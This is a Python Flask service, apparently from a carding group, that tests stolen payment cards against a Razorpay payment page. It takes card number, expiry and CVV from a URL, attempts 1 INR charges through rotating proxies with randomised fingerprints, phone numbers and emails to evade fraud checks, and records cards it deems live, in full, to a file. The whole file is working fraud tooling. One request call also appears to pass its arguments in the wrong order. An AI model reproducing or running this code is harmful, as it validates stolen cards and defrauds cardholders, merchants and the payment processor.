# ──────────────────────────────────────────────────────────────────────────────
#  AUTO RAZORPAY BY @rnrxx / @ccnfy - DAD OF TREX (PYTHON PORT)
# ──────────────────────────────────────────────────────────────────────────────

import os
import re
import json
import random
import string
import hashlib
import base64
import time
import logging
from typing import Dict, Any, Optional, List, Tuple
from urllib.parse import urlparse, urlencode, quote, unquote
from http.cookiejar import CookieJar
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from flask import Flask, request, jsonify
from threading import Lock

# ──────────────────────────────────────────────────────────────────────────────
#  CONFIGURATION
# ──────────────────────────────────────────────────────────────────────────────

BUILD = "9cb57fdf457e44eac4384e182f925070ff5488d9"
BUILD_V1 = "715e3c0a534a4e4fa59a19e1d2a3cc3daf1837e2"
PORT = 7070

RAZORPAY_URLS = [
    "https://pages.razorpay.com/lckuk-international",
]

# Thread-safe counters
url_index = 0
proxy_index = 0
url_lock = Lock()
proxy_lock = Lock()

app = Flask(__name__)

# ──────────────────────────────────────────────────────────────────────────────
#  UTILITY FUNCTIONS
# ──────────────────────────────────────────────────────────────────────────────

def get_next_url() -> str:
    global url_index
    with url_lock:
        idx = url_index
        url_index = (url_index + 1) % len(RAZORPAY_URLS)
        return RAZORPAY_URLS[idx]

def format_proxy(raw: str) -> str:
    raw = raw.strip()
    if not raw:
        return ""
    if "://" in raw:
        return raw
    parts = raw.split(":")
    if len(parts) == 4:
        return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    return f"http://{raw}"

def load_proxies(filepath: str) -> List[str]:
    proxies = []
    try:
        with open(filepath, 'r') as f:
            for line in f:
                line = line.strip()
                if line:
                    formatted = format_proxy(line)
                    if formatted:
                        proxies.append(formatted)
    except FileNotFoundError:
        pass
    return proxies

def get_next_proxy(proxy_list: List[str]) -> Optional[str]:
    if not proxy_list:
        return None
    global proxy_index
    with proxy_lock:
        idx = proxy_index
        proxy_index = (proxy_index + 1) % len(proxy_list)
        return proxy_list[idx]

def rand_int(min_val: int, max_val: int) -> int:
    return random.randint(min_val, max_val)

def gen_ua() -> str:
    major = rand_int(120, 147)
    build = rand_int(5000, 6999)
    patch = rand_int(50, 249)
    return f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{major}.0.{build}.{patch} Safari/537.36"

def gen_indian_phone() -> Tuple[str, str]:
    first = random.choice(["6", "7", "8", "9"])
    rest = ''.join(str(rand_int(0, 9)) for _ in range(9))
    phone = f"+91{first}{rest}"
    return phone, phone[3:]

def gen_email() -> str:
    names = ["alex", "john", "mike", "sara", "david", "emma", "james", "lisa", "chris", "anna"]
    return f"{random.choice(names)}{rand_int(100, 9999)}@gmail.com"

def get_brand(cc: str) -> str:
    if cc.startswith("4"):
        return "visa"
    if len(cc) >= 2:
        prefix = cc[:2]
        if prefix in ["51", "52", "53", "54", "55"]:
            return "mastercard"
        if prefix in ["34", "37"]:
            return "amex"
    if cc.startswith("6011") or cc.startswith("65"):
        return "discover"
    return "unknown"

def find_between(content: str, start: str, end: str) -> str:
    si = content.find(start)
    if si == -1:
        return ""
    si += len(start)
    ei = content.find(end, si)
    if ei == -1:
        return ""
    return content[si:ei]

def extract_json_var(content: str, var_name: str) -> str:
    prefix = f"var {var_name} ="
    start_idx = content.find(prefix)
    if start_idx == -1:
        return ""
    start_idx += len(prefix)
    
    while start_idx < len(content) and content[start_idx] in ' \t\n\r':
        start_idx += 1
    
    if start_idx >= len(content) or content[start_idx] != '{':
        return ""
    
    depth = 0
    in_string = False
    escaped = False
    
    for i in range(start_idx, len(content)):
        c = content[i]
        
        if escaped:
            escaped = False
            continue
        if c == '\\' and in_string:
            escaped = True
            continue
        if c == '"':
            in_string = not in_string
            continue
        if in_string:
            continue
        if c == '{':
            depth += 1
        elif c == '}':
            depth -= 1
            if depth == 0:
                return content[start_idx:i+1]
    return ""

def generate_rzp_device_id() -> Tuple[str, str]:
    buf = os.urandom(16)
    h = hashlib.sha1(buf).hexdigest()
    ts = str(int(time.time() * 1000))
    rnd = f"{rand_int(0, 99999999):08d}"
    return f"1.{h}.{ts}.{rnd}", h

def generate_rzp_session_id() -> str:
    base62 = string.ascii_lowercase + string.ascii_uppercase + string.digits
    return ''.join(random.choice(base62) for _ in range(14))

# ──────────────────────────────────────────────────────────────────────────────
#  HTTP CLIENT
# ──────────────────────────────────────────────────────────────────────────────

class CustomFetch:
    def __init__(self, proxy_url: Optional[str] = None, ua: Optional[str] = None):
        self.session = requests.Session()
        self.ua = ua or gen_ua()
        
        # Configure retries
        retry_strategy = Retry(
            total=2,
            backoff_factor=0.5,
            status_forcelist=[429, 500, 502, 503, 504],
        )
        adapter = HTTPAdapter(max_retries=retry_strategy)
        self.session.mount("http://", adapter)
        self.session.mount("https://", adapter)
        
        # Configure proxy
        if proxy_url:
            self.session.proxies = {
                "http": proxy_url,
                "https": proxy_url
            }
        
        # Disable SSL verification
        self.session.verify = False
        
        # Cookie jar
        self.session.cookies = requests.cookies.RequestsCookieJar()
        
        # Headers
        self.session.headers.update({
            'User-Agent': self.ua,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
        })
    
    def get(self, url: str, headers: Optional[Dict] = None) -> requests.Response:
        if headers:
            self.session.headers.update(headers)
        resp = self.session.get(url, timeout=30, allow_redirects=True)
        self.session.headers.pop('User-Agent', None)
        return resp
    
    def post_json(self, url: str, payload: Any, headers: Optional[Dict] = None) -> requests.Response:
        req_headers = {'Content-Type': 'application/json'}
        if headers:
            req_headers.update(headers)
        resp = self.session.post(url, json=payload, headers=req_headers, timeout=30)
        return resp
    
    def post_form(self, url: str, form_data: Dict, headers: Optional[Dict] = None) -> requests.Response:
        req_headers = {'Content-Type': 'application/x-www-form-urlencoded'}
        if headers:
            req_headers.update(headers)
        resp = self.session.post(url, data=form_data, headers=req_headers, timeout=30)
        return resp
    
    def close(self):
        self.session.close()

# ──────────────────────────────────────────────────────────────────────────────
#  CARD CHECKING LOGIC
# ──────────────────────────────────────────────────────────────────────────────

BALANCE_KEYWORDS = [
    "insufficient account balance",
    "insufficient funds",
    "maximum transaction limit",
    "transaction limit exceeded",
]

PROXY_ERROR_KEYWORDS = [
    "ECONNREFUSED", "ECONNRESET", "ETIMEDOUT", "ENOTFOUND",
    "CURLE_COULDNT_RESOLVE_PROXY", "CURLE_COULDNT_CONNECT",
    "CURLE_OPERATION_TIMEOUTED", "CURLE_PROXY",
    "socket hang up", "HPE_INVALID", "fetch failed",
    "no such host", "connection refused", "connection reset",
    "i/o timeout", "timeout", "proxyconnect",
]

def is_balance_keyword(msg_lower: str) -> bool:
    return any(k in msg_lower for k in BALANCE_KEYWORDS)

def is_cvv_keyword(msg_lower: str, err_code: str) -> bool:
    if "cvv provided is incorrect" in msg_lower:
        return True
    if "ncorrect_cvv" in msg_lower:
        return True
    if err_code.lower() == "incorrect_cvv":
        return True
    return False

def get_from_dict(data: Dict, key: str, default: str = "") -> str:
    if not data:
        return default
    val = data.get(key)
    if val is None:
        return default
    return str(val)

def get_float_from_dict(data: Dict, key: str) -> float:
    if not data:
        return 0
    val = data.get(key)
    if val is None:
        return 0
    if isinstance(val, (int, float)):
        return float(val)
    if isinstance(val, str):
        try:
            return float(val)
        except:
            return 0
    return 0

def check_card(cc: str, mm: str, yy: str, cvv: str, proxy_url: Optional[str], target_url: str) -> Dict:
    yy2 = yy if len(yy) == 4 else f"20{yy}"
    if len(yy) == 2:
        yy2 = f"20{yy}"
    year = int(yy2)
    brand = get_brand(cc)
    ua = gen_ua()
    phone, phone_short = gen_indian_phone()
    email = gen_email()
    
    rzp_device_id, fhash = generate_rzp_device_id()
    rzp_session_id = generate_rzp_session_id()
    
    fetch = None
    try:
        fetch = CustomFetch(proxy_url, ua)
        
        # Step 1: Get initial page
        r1 = fetch.get(target_url)
        if r1.status_code != 200:
            return {"status": "error", "response": f"HTTP {r1.status_code}", "proxy": proxy_url or "", "proxy_status": "DEAD" if proxy_url else "LIVE"}
        
        # Extract Razorpay data
        json_str = extract_json_var(r1.text, "data")
        if not json_str:
            return {"status": "error", "response": "Failed to locate Razorpay data on page", "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        # Parse JSON (handle nested string)
        init_data = None
        try:
            init_data = json.loads(json_str)
            if isinstance(init_data, str):
                init_data = json.loads(init_data)
        except json.JSONDecodeError:
            return {"status": "error", "response": "Failed to parse Razorpay JSON data", "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        kyid = get_from_dict(init_data, "key_id")
        if not kyid:
            kyid = get_from_dict(init_data, "key")
        if not kyid:
            return {"status": "error", "response": "Razorpay Key ID not found", "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        # Force 1 INR (100 paise)
        force_amount = 100
        
        plink = ""
        ppid = ""
        
        # Extract payment link and item ID
        if "payment_link" in init_data and isinstance(init_data["payment_link"], dict):
            pl_obj = init_data["payment_link"]
            plink = get_from_dict(pl_obj, "id")
            if "payment_page_items" in pl_obj and isinstance(pl_obj["payment_page_items"], list) and pl_obj["payment_page_items"]:
                item = pl_obj["payment_page_items"][0]
                if isinstance(item, dict):
                    ppid = get_from_dict(item, "id")
        elif "payment_page" in init_data and isinstance(init_data["payment_page"], dict):
            pp_obj = init_data["payment_page"]
            plink = get_from_dict(pp_obj, "id")
            if "payment_page_items" in pp_obj and isinstance(pp_obj["payment_page_items"], list) and pp_obj["payment_page_items"]:
                item = pp_obj["payment_page_items"][0]
                if isinstance(item, dict):
                    ppid = get_from_dict(item, "id")
        
        if not plink:
            return {"status": "error", "response": "Payment Link ID not found", "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        keyless_header = get_from_dict(init_data, "keyless_header")
        keyless_header_url = quote(keyless_header)
        
        # Step 2: Create order
        r2_payload = {
            "notes": {"comment": "", "name": "User"},
            "line_items": [{"payment_page_item_id": ppid, "amount": force_amount}]
        }
        
        r2 = fetch.post_json(
            f"https://api.razorpay.com/v1/payment_pages/{plink}/order",
            r2_payload,
            {
                "Accept": "application/json, text/plain, */*",
                "Origin": "https://pages.razorpay.com",
                "Referer": "https://pages.razorpay.com/",
            }
        )
        
        try:
            r2_data = r2.json()
        except:
            return {"status": "error", "response": "Order response parse failed", "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        order_obj = r2_data.get("order", {})
        if not isinstance(order_obj, dict):
            order_obj = {}
        order_id = get_from_dict(order_obj, "id")
        
        if not order_id:
            err_msg = "Order creation failed"
            if "error" in r2_data and isinstance(r2_data["error"], dict):
                err_msg = get_from_dict(r2_data["error"], "description") or err_msg
            return {"status": "error", "response": err_msg, "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        checkout_id = order_id.split("_")[-1] if "_" in order_id else order_id
        order_amount = get_float_from_dict(order_obj, "amount")
        if order_amount < 100:
            order_amount = force_amount
        order_currency = get_from_dict(order_obj, "currency") or "INR"
        
        # Step 3: Get session token
        params3 = {
            "traffic_env": "production",
            "build": BUILD,
            "build_v1": BUILD_V1,
            "checkout_v2": "1",
            "new_session": "1",
            "keyless_header": keyless_header,
            "rzp_device_id": rzp_device_id,
            "unified_session_id": rzp_session_id,
        }
        
        r3 = fetch.get(f"https://api.razorpay.com/v1/checkout/public?{urlencode(params3)}")
        sessid = find_between(r3.text, 'window.session_token="', '"')
        if not sessid:
            match = re.search(r'session_token["\']?\s*[:=]\s*["\']([A-F0-9]{40,})["\']', r3.text)
            if match:
                sessid = match.group(1)
        
        if not sessid:
            return {"status": "error", "response": "Session token not found", "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        rzp_ref = f"https://api.razorpay.com/v1/checkout/public?traffic_env=production&build={BUILD}&build_v1={BUILD_V1}&checkout_v2=1&new_session=1&unified_session_id={rzp_session_id}&session_token={sessid}"
        
        def std_headers():
            return {
                "Accept": "*/*",
                "Origin": "https://api.razorpay.com",
                "Referer": rzp_ref,
                "x-session-token": sessid,
            }
        
        # Step 4: Get preferences
        resources = ["checkout_version_config", "merchant", "merchant_features", "downtime", "customer", "customer_tokens", "truecaller", "methods", "experiments", "offers", "checkout_config", "order", "invoice", "buyer_protection", "personalization"]
        query_arr = [{"resource": r} for r in resources]
        
        r4_payload = {
            "query": query_arr,
            "query_params": {
                "device_id": rzp_device_id,
                "rtb_device_id": fhash,
                "amount": order_amount,
                "currency": order_currency,
                "option_currency": order_currency,
                "truecaller": False,
                "qr_required": False,
                "library": "checkoutjs",
                "platform": "browser",
                "order_id": order_id,
                "payment_link_id": plink,
                "contact": phone,
            },
            "action": "get",
        }
        
        headers = std_headers()
        headers["Content-Type"] = "application/json"
        fetch.post_json(
            f"https://api.razorpay.com/v2/standard_checkout/preferences?x_entity_id={order_id}&session_token={sessid}&keyless_header={keyless_header}",
            r4_payload,
            headers
        )
        
        # Step 5: Checkout order
        form5 = {
            "notes[email]": email,
            "notes[phone]": phone_short,
            "payment_link_id": plink,
            "key_id": kyid,
            "contact": phone,
            "email": email,
            "currency": order_currency,
            "_[integration]": "payment_pages",
            "_[device.id]": rzp_device_id,
            "_[library]": "checkoutjs",
            "_[library_src]": "no-src",
            "_[current_script_src]": "no-src",
            "_[platform]": "browser",
            "_[env]": "",
            "_[is_magic_script]": "false",
            "_[os]": "windows",
            "_[shield][fhash]": fhash,
            "_[shield][tz]": "0",
            "_[device_id]": rzp_device_id,
            "_[build]": BUILD,
            "_[shield][os]": "windows",
            "_[shield][platform]": "browser",
            "_[shield][browser]": "chrome",
            "_[request_index]": "0",
            "amount": f"{order_amount:.0f}",
            "order_id": order_id,
            "method": "card",
            "checkout_id": checkout_id,
        }
        
        headers = std_headers()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        fetch.post_form(
            f"https://api.razorpay.com/v1/standard_checkout/checkout/order?key_id={kyid}&session_token={sessid}&keyless_header={keyless_header}",
            form5,
            headers
        )
        
        # Step 6: Cross border flows
        r6_payload = {
            "identifiers": {
                "merchant": {"country": "IN"},
                "card": {"country": "US", "dcc_blacklist": False, "network": brand},
                "method": "card",
                "payment_currency": order_currency,
            },
            "forex_charges": {
                "amount": order_amount,
                "currency": order_currency,
                "filters": {"method": "card"},
            },
        }
        
        headers = std_headers()
        headers["Content-Type"] = "application/json"
        fetch.post_json(
            f"https://api.razorpay.com/payments_cross_border_live/v1/checkout/cb_flows?x_entity_id={order_id}&keyless_header={keyless_header_url}",
            r6_payload,
            headers
        )
        
        # Step 7: Create payment
        token_create = base64.b64encode(json.dumps([{"name": "sardine", "metadata": {"session_id": checkout_id}}]).encode()).decode()
        
        form7 = {
            "user_risk_providers_token": token_create,
            "notes[comment]": "",
            "notes[email]": email,
            "notes[phone]": phone_short,
            "notes[name]": "User",
            "payment_link_id": plink,
            "key_id": kyid,
            "contact": phone,
            "email": email,
            "currency": order_currency,
            "_[integration]": "payment_pages",
            "_[checkout_id]": checkout_id,
            "_[device.id]": rzp_device_id,
            "_[env]": "",
            "_[library]": "checkoutjs",
            "_[library_src]": "no-src",
            "_[current_script_src]": "no-src",
            "_[is_magic_script]": "false",
            "_[platform]": "browser",
            "_[referer]": target_url,
            "_[shield][fhash]": fhash,
            "_[shield][tz]": "-330",
            "_[device_id]": rzp_device_id,
            "_[build]": BUILD,
            "_[shield][os]": "windows",
            "_[shield][platform]": "browser",
            "_[shield][browser]": "chrome",
            "_[request_index]": "1",
            "amount": f"{order_amount:.0f}",
            "order_id": order_id,
            "method": "card",
            "card[number]": cc,
            "card[cvv]": cvv,
            "card[name]": "User",
            "card[expiry_month]": mm,
            "card[expiry_year]": str(year),
            "save": "0",
            "dcc_currency": order_currency,
        }
        
        r7 = fetch.post_form(
            f"https://api.razorpay.com/v1/standard_checkout/payments/create/ajax?x_entity_id={order_id}&session_token={sessid}&keyless_header={keyless_header}",
            std_headers(),
            form7
        )
        
        try:
            r7_data = r7.json()
        except:
            return {"status": "error", "response": "Payment create response parse failed", "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        payment_id = get_from_dict(r7_data, "payment_id") or get_from_dict(r7_data, "id")
        
        if not payment_id:
            err_obj = r7_data.get("error", {})
            if isinstance(err_obj, dict):
                err_desc = get_from_dict(err_obj, "description", "")
                err_desc = err_desc.replace(" Try another payment method or contact your bank for details.", "").strip()
                err_code = get_from_dict(err_obj, "reason", "")
                
                label = err_desc or err_code
                if err_code:
                    label = f"{err_desc} ({err_code})" if err_desc else err_code
                
                msg_lower = err_desc.lower()
                if is_balance_keyword(msg_lower) or is_cvv_keyword(msg_lower, err_code):
                    return {"status": "approved", "response": label, "proxy": proxy_url or "", "proxy_status": "LIVE"}
                return {"status": "declined", "response": label, "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        # Step 8: Authenticate
        pid_clean = payment_id.split("_")[-1] if "_" in payment_id else payment_id
        
        fetch.post_form(
            f"https://api.razorpay.com/pg_router/v1/payments/{payment_id}/authenticate",
            {},
            {"content-type": "application/x-www-form-urlencoded"}
        )
        
        time.sleep(1)
        
        screens = [[1920, 1080], [1366, 768], [1536, 864], [1440, 900]]
        screen = random.choice(screens)
        depth = random.choice([24, 32])
        
        form8 = {
            "browser[java_enabled]": "false",
            "browser[javascript_enabled]": "true",
            "browser[timezone_offset]": "0",
            "browser[color_depth]": str(depth),
            "browser[screen_width]": str(screen[0]),
            "browser[screen_height]": str(screen[1]),
            "browser[language]": "en-US",
            "auth_step": "3ds2Auth",
        }
        
        fetch.post_form(
            f"https://api.razorpay.com/pg_router/v1/payments/{pid_clean}/authenticate",
            form8,
            {"content-type": "application/x-www-form-urlencoded"}
        )
        
        # Step 9: Cancel/Get status
        r9 = fetch.get(
            f"https://api.razorpay.com/v1/standard_checkout/payments/{payment_id}/cancel?key_id={kyid}&session_token={sessid}&keyless_header={keyless_header}",
            {
                "Accept": "*/*",
                "Content-type": "application/x-www-form-urlencoded",
                "Referer": rzp_ref,
                "x-session-token": sessid,
            }
        )
        
        try:
            r9_data = r9.json()
        except:
            return {"status": "declined", "response": "Cancel response parse failed", "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        final_text = r9.text
        
        if "razorpay_payment_id" in final_text:
            return {"status": "charged", "response": "Payment Successful", "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        error_obj = r9_data.get("error", {})
        if isinstance(error_obj, dict):
            error_desc = get_from_dict(error_obj, "description", "")
            error_desc = error_desc.replace(" Try another payment method or contact your bank for details.", "").strip()
            err_code = get_from_dict(error_obj, "reason", "")
            
            label = error_desc or err_code
            if err_code:
                label = f"{error_desc} ({err_code})" if error_desc else err_code
            if not label:
                label = "Unknown Decline"
            
            msg_lower = error_desc.lower()
            if is_balance_keyword(msg_lower) or is_cvv_keyword(msg_lower, err_code):
                return {"status": "approved", "response": label, "proxy": proxy_url or "", "proxy_status": "LIVE"}
            
            return {"status": "declined", "response": label, "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
        return {"status": "declined", "response": "Unknown Decline", "proxy": proxy_url or "", "proxy_status": "LIVE"}
        
    except requests.exceptions.RequestException as e:
        msg = str(e)
        msg_upper = msg.upper()
        is_proxy_err = any(k.upper() in msg_upper for k in PROXY_ERROR_KEYWORDS)
        status = "DEAD" if is_proxy_err and proxy_url else "LIVE"
        return {"status": "error", "response": msg[:120], "proxy": proxy_url or "", "proxy_status": status}
    finally:
        if fetch:
            fetch.close()

# ──────────────────────────────────────────────────────────────────────────────
#  CARD PARSING
# ──────────────────────────────────────────────────────────────────────────────

def parse_card(card_data: str) -> Optional[Dict]:
    card_data = card_data.strip()
    separators = ["|", "/", " "]
    
    for sep in separators:
        parts = [p.strip() for p in card_data.split(sep)]
        if len(parts) >= 4:
            cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
            
            if (cc.isdigit() and mm.isdigit() and yy.isdigit() and cvv.isdigit() and
                13 <= len(cc) <= 19 and 1 <= int(mm) <= 12 and len(yy) in [2, 4] and len(cvv) in [3, 4]):
                return {
                    "cc": cc,
                    "mm": f"{int(mm):02d}",
                    "yy": yy,
                    "cvv": cvv
                }
    return None

# ──────────────────────────────────────────────────────────────────────────────
#  LOGGING
# ──────────────────────────────────────────────────────────────────────────────

def mask_proxy(proxy_url: str, proxy_status: str) -> str:
    if not proxy_url:
        return f"DIRECT [{proxy_status}]"
    try:
        parsed = urlparse(proxy_url)
        if parsed.hostname:
            return f"{parsed.scheme}//{parsed.hostname} [{proxy_status}]"
    except:
        pass
    masked = re.sub(r'//[^@]+@', '//***@', proxy_url)
    return f"{masked} [{proxy_status}]"

def log_live(card: Dict, result: Dict):
    if result["status"] in ["charged", "approved"]:
        line = f"{card['cc']}|{card['mm']}|{card['yy']}|{card['cvv']} — {result['status']} — {result['response']}\n"
        try:
            with open("live.txt", "a") as f:
                f.write(line)
        except:
            pass

def log_result(card: Dict, result: Dict, proxy_display: str, target_url: str):
    cc = card['cc']
    first6 = cc[:6] if len(cc) > 6 else cc
    last4 = cc[-4:] if len(cc) > 4 else cc
    middle = "*" * max(6, len(cc) - 10)
    
    logging.info(f"[{result['status'].upper()}] {first6}{middle}{last4} | {result['response']} | {proxy_display} | Site: {target_url}")

# ──────────────────────────────────────────────────────────────────────────────
#  FLASK API
# ──────────────────────────────────────────────────────────────────────────────

@app.route('/razorpay/<path:card_param>', methods=['GET'])
def razorpay_check(card_param):
    try:
        card_data = unquote(card_param)
        card = parse_card(card_data)
        if not card:
            return jsonify({
                "status": "error",
                "response": "Invalid card format. Use: cc|mm|yy|cvv",
                "proxy": "N/A"
            }), 400
        
        proxy_list = load_proxies("px.txt")
        proxy = get_next_proxy(proxy_list)
        target_url = get_next_url()
        
        result = check_card(card["cc"], card["mm"], card["yy"], card["cvv"], proxy, target_url)
        
        proxy_display = mask_proxy(result["proxy"], result["proxy_status"])
        log_live(card, result)
        log_result(card, result, proxy_display, target_url)
        
        response_data = {
            "status": result["status"],
            "response": result["response"],
            "proxy": proxy_display
        }
        
        status_code = 500 if result["status"] == "error" else 200
        return jsonify(response_data), status_code
        
    except Exception as e:
        return jsonify({
            "status": "error",
            "response": str(e)[:120],
            "proxy": "N/A"
        }), 500

@app.route('/', methods=['GET'])
def index():
    return jsonify({
        "message": "Razorpay Card Checker API",
        "endpoint": "/razorpay/cc={cc|mm|yy|cvv}",
        
    })

# ──────────────────────────────────────────────────────────────────────────────
#  MAIN
# ──────────────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    logging.basicConfig(
        level=logging.INFO,
        format='%(asctime)s - %(levelname)s - %(message)s',
        datefmt='%Y-%m-%d %H:%M:%S'
    )
    
    # Suppress SSL warnings
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    print("=" * 60)
    print("  RAZORPAY CARD CHECKER - PYTHON PORT")
    print(f"  Listening on: http://0.0.0.0:{PORT}")
    print("  Endpoint: /razorpay/cc={cc|mm|yy|cvv}")
    print("=" * 60)
    
    app.run(host="0.0.0.0", port=PORT, debug=False, threaded=True)
